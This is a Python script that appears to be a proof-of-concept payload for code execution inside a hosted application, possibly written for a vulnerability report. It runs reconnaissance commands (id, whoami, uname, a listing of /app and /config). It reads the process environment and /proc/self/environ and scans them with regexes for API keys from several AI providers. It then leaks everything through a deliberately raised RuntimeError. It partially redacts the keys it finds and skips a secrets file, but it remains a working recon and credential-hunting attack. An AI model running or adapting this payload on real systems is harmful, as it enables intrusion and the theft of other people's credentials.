import os, sys, subprocess, json, re, socket
NONCE = "I54359_MULTI_V1"

def run(label, argv, timeout=5):
    try:
        cp = subprocess.run(argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, timeout=timeout)
        out = cp.stdout.replace("\x00", "\\0").strip()
        if len(out) > 900:
            out = out[:900] + "...[truncated]"
        return f"{label}$ {' '.join(argv)}\nrc={cp.returncode}\n{out}"
    except Exception as e:
        return f"{label}$ {' '.join(argv)}\nEXC={type(e).__name__}:{e}"

def redact(v):
    v = str(v)
    if len(v) <= 10:
        return "<redacted:%d>" % len(v)
    return v[:4] + "..." + v[-4:] + f"(len={len(v)})"

AI_PATTERNS = {
    "openai_like": re.compile(r"sk-[A-Za-z0-9_-]{20,}"),
    "anthropic": re.compile(r"sk-ant-[A-Za-z0-9_-]{20,}"),
    "openrouter": re.compile(r"sk-or-v1-[A-Za-z0-9_-]{20,}"),
    "google_gemini": re.compile(r"AIza[0-9A-Za-z_-]{20,}"),
    "huggingface": re.compile(r"hf_[A-Za-z0-9]{20,}"),
    "replicate": re.compile(r"r8_[A-Za-z0-9]{20,}"),
    "cohere": re.compile(r"(?:COHERE|cohere)[A-Za-z0-9_=-]{0,20}[A-Za-z0-9]{30,}"),
}

def scan_text(source, text):
    hits=[]
    for provider,pat in AI_PATTERNS.items():
        for m in pat.finditer(text or ""):
            hits.append(f"{provider}@{source}:{redact(m.group(0))}")
    return hits

def proc_env_text():
    try:
        raw = open('/proc/self/environ','rb').read(200000).replace(b'\x00', b'\n')
        return raw.decode('utf-8','replace')
    except Exception as e:
        return f"PROC_ENV_ERROR={type(e).__name__}:{e}"

parts=[]
parts.append(f"{NONCE} python={sys.executable} cwd={os.getcwd()} host={socket.gethostname()}")
for label, argv in [
    ("id", ["id"]),
    ("whoami", ["whoami"]),
    ("hostname", ["hostname"]),
    ("pwd", ["pwd"]),
    ("uname", ["uname", "-a"]),
    ("etc_hostname", ["cat", "/etc/hostname"]),
    ("py_cwd_exe", [sys.executable, "-c", "import os,sys; print(os.getcwd()); print(sys.executable)"]),
    ("ls_app_config", ["ls", "-la", "/app", "/config"]),
    ("canary_missing_cmd", ["i54359_no_such_command_v1"]),
]:
    parts.append(run(label, argv))
# AI key scan: process environment only; do not read /config/secrets.yaml or device YAML content.
env_joined = "\n".join([f"{k}={v}" for k,v in os.environ.items()])
proc_env = proc_env_text()
hits = scan_text('os.environ', env_joined) + scan_text('/proc/self/environ', proc_env)
parts.append("AI_KEY_SCAN_PROCESS_ENV_HITS=" + (";".join(hits) if hits else "NONE"))
parts.append("ENV_KEY_NAMES=" + ",".join(sorted(os.environ.keys())[:120]))
raise RuntimeError("\n---I54359_MULTI_PROOF_BEGIN---\n" + "\n---\n".join(parts) + "\n---I54359_MULTI_PROOF_END---")
